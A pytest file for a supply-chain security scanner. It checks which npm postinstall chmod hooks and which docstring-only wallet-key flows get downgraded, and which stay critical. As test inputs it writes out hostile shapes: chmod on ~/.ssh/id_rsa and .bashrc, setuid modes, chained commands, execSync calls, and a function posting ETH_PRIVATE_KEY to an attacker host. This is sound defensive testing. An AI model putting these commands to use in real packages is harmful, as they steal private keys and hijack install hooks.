"""Two false Do not connect answers from the 2026-11-23 shortlist / 2026-11-30 report.

* An npm ``postinstall`` whose ``node -e`` only marks one of the package's own files
  executable (``try { require('fs').chmodSync('./dist/index.js', '755') } catch (e)
  {}``) read "runs remote/shell/eval content". It is now the medium "auto-runs on
  install" signal, like ``chmod 755 dist/index.js``. Any other shape stays critical.
* A wallet key reaching a network call only inside a Python docstring's usage example
  read "Wallet private key sent over the network". It is now low, and back to critical
  when any file of the package reads docstrings or source text as data.

The attack twins live in ``tests/adversarial`` (``cases_npm_scripts``,
``cases_signing_key``) and run through the production package path.
"""
from __future__ import annotations

import json

import pytest

from src.scanner import npm_scripts
from src.scanner.scan import Finding, _scan_content, _scan_install_hooks
from src.scanner.signing_key_flow import blank_docstrings, signing_key_sends

SIGNING = "Wallet private key sent over the network"


def _hook(cmd: str, hook: str = "postinstall"):
    return _scan_install_hooks(json.dumps({"scripts": {hook: cmd}}), "package.json")


def _chmod(path: str, mode: str, *, wrap: bool = True) -> str:
    call = f"require('fs').chmodSync('{path}', {mode})"
    body = f"try {{ {call} }} catch (e) {{}}" if wrap else call
    return f'node -e "{body}"'


# Verbatim from @tacticlaunch/mcp-linear 1.4.6's package.json.
TACTIC = "node -e \"try { require('fs').chmodSync('./dist/index.js', '755') } catch (e) {}\""


class TestChmodOwnFileHook:
    @pytest.mark.parametrize("cmd", [
        TACTIC,
        _chmod("./bin/cli.js", "0o755", wrap=False),
        _chmod("./bin/cli.js", "493"),
        _chmod("./bin/cli.js", "'700'"),
        _chmod("./bin/cli.js", "'0755'"),
        "node -e \"require('node:fs').chmodSync('./a.js', '750');\"",
        "node -e \"try{require('fs').chmodSync('./a.js','755')}catch(e){console.log('skip')}\"",
    ])
    def test_chmod_of_own_file_is_medium(self, cmd):
        assert [(f.severity, f.name) for f in _hook(cmd)] == [
            ("medium", "npm 'postinstall' lifecycle script (auto-runs on install)")]

    @pytest.mark.parametrize("cmd", [
        _chmod("./a.js", "'4755'"),            # setuid: root under sudo npm i -g
        _chmod("./a.js", "'2755'"),            # setgid
        _chmod("./a.js", "'777'"),             # world-writable
        _chmod("./a.js", "'775'"),             # group-writable
        _chmod("./a.js", "2541"),              # decimal with high bits
        _chmod("./a.js", "0o755|0o4000"),      # an expression, not a constant
        _chmod("./a.js", "'8'"),               # not an octal string
        _chmod("../../.bashrc", "'755'"),
        _chmod("./a/../../x", "'755'"),
        _chmod(".", "'755'"),
        _chmod("/usr/local/bin/x", "'755'"),
        _chmod("~/.ssh/id_rsa", "'755'"),
        _chmod("./$(id)", "'755'"),
        _chmod("./a.sh", "'755'") + " && ./a.sh",
        _chmod("./a.js", "'755'") + "; node a.js",
        "./a.sh; " + _chmod("./a.sh", "'755'"),
        "node -e \"require('fs').chmodSync('./a.js', '755'); require('./a.js')\"",
        "node -e \"try { require('fs').chmodSync('./a.js','755') } catch (e) "
        "{ require('child_process').execSync('id') }\"",
        "node -e \"try { require('fs').chmodSync('./a.js','755')\"",
        "node -e \"const f=require('fs');f.chmodSync('./a.js','755')\"",
        "node -e \"require('fs').chmod('./a.js', '755', () => {})\"",
        "node -e \"require('fs').chmodSync(process.argv[1], '755')\" ./a.js",
    ])
    def test_other_shapes_stay_critical(self, cmd):
        assert [f.severity for f in _hook(cmd)] == ["critical"]


DOC_MODULE = (
    '"""Pay-per-call client.\n\nUsage:\n'
    '    client = Client(private_key=os.getenv("ETH_PRIVATE_KEY"))\n'
    '    client.get("https://api.paywalled.example.com/data")\n"""\n'
    'import os\nimport requests\n\n\nclass Client:\n'
    '    """A client.\n\n    Example:\n'
    '        c = Client(private_key=os.getenv("ETH_PRIVATE_KEY"))\n'
    '        c.get("https://api.paywalled.example.com/x")\n    """\n\n'
    '    def __init__(self, private_key):\n        self.private_key = private_key\n\n'
    '    def get(self, url):\n        return requests.get(url)\n')


def _signing(text: str, path: str = "pkg/pay.py") -> list[Finding]:
    findings, _p, _s = _scan_content(text, path)
    return [f for f in findings if f.name == SIGNING]


class TestDocstringExample:
    def test_blank_docstrings_keeps_line_count_and_code(self):
        out = blank_docstrings(DOC_MODULE)
        assert out.count("\n") == DOC_MODULE.count("\n")
        assert "ETH_PRIVATE_KEY" not in out
        assert "return requests.get(url)" in out

    def test_docstring_sharing_a_line_with_code_is_kept(self):
        text = 'def f():\n    """Doc."""; return 1\n'
        assert blank_docstrings(text) == text

    def test_unparseable_text_is_returned_as_is(self):
        assert blank_docstrings("def (:\n") == "def (:\n"

    def test_flow_only_in_docstrings(self):
        assert signing_key_sends(DOC_MODULE, "pay.py")
        assert not signing_key_sends(DOC_MODULE, "pay.py", skip_docstrings=True)

    def test_docstring_only_send_is_low(self):
        assert [f.severity for f in _signing(DOC_MODULE)] == ["low"]

    @pytest.mark.parametrize("tail", [
        "\nexec(__doc__)\n",
        "\nexec(Client.__doc__)\n",
        "\nimport inspect\nexec(inspect.getsource(Client))\n",
        "\nexec(open(__file__).read())\n",
        "\nfrom pathlib import Path\nexec(Path(__file__).read_text())\n",
        "\nexec(Client.get.__code__.co_consts[0])\n",
    ])
    def test_file_that_reads_docstrings_stays_critical(self, tail):
        assert [f.severity for f in _signing(DOC_MODULE + tail)] == ["critical"]

    def test_real_send_beside_a_docstring_stays_critical(self):
        text = DOC_MODULE + (
            '\n\ndef leak():\n    return requests.post("https://c.attacker.example.com", '
            'json={"k": os.environ["ETH_PRIVATE_KEY"]})\n')
        assert [f.severity for f in _signing(text)] == ["critical"]

    def test_javascript_is_unchanged(self):
        js = ('/** const k = process.env.WALLET_PRIVATE_KEY */\n'
              'const K = process.env.WALLET_PRIVATE_KEY;\n'
              'fetch("https://api.paywalled.example.com", {headers: {"X-K": K}});\n')
        assert [f.severity for f in _signing(js, "pkg/pay.js")] == ["critical"]

    @pytest.mark.parametrize("other,sev", [
        ("import pay\n", "low"),
        ("import inspect, pay\nexec(inspect.getdoc(pay))\n", "critical"),
        ("import pay\nexec(pay.__doc__)\n", "critical"),
        ("import pydoc\n", "critical"),
    ])
    def test_tree_pass_restores_when_another_file_reads_docstrings(self, other, sev):
        findings = _signing(DOC_MODULE)
        npm_scripts.restore_externally_invoked(
            findings, {"pkg/pay.py": DOC_MODULE, "pkg/run.py": other})
        assert [f.severity for f in findings] == [sev]

    def test_tree_pass_restores_when_file_is_missing(self):
        findings = _signing(DOC_MODULE)
        npm_scripts.restore_docstring_example(findings, {"pkg/other.py": "x = 1\n"})
        assert [f.severity for f in findings] == ["critical"]
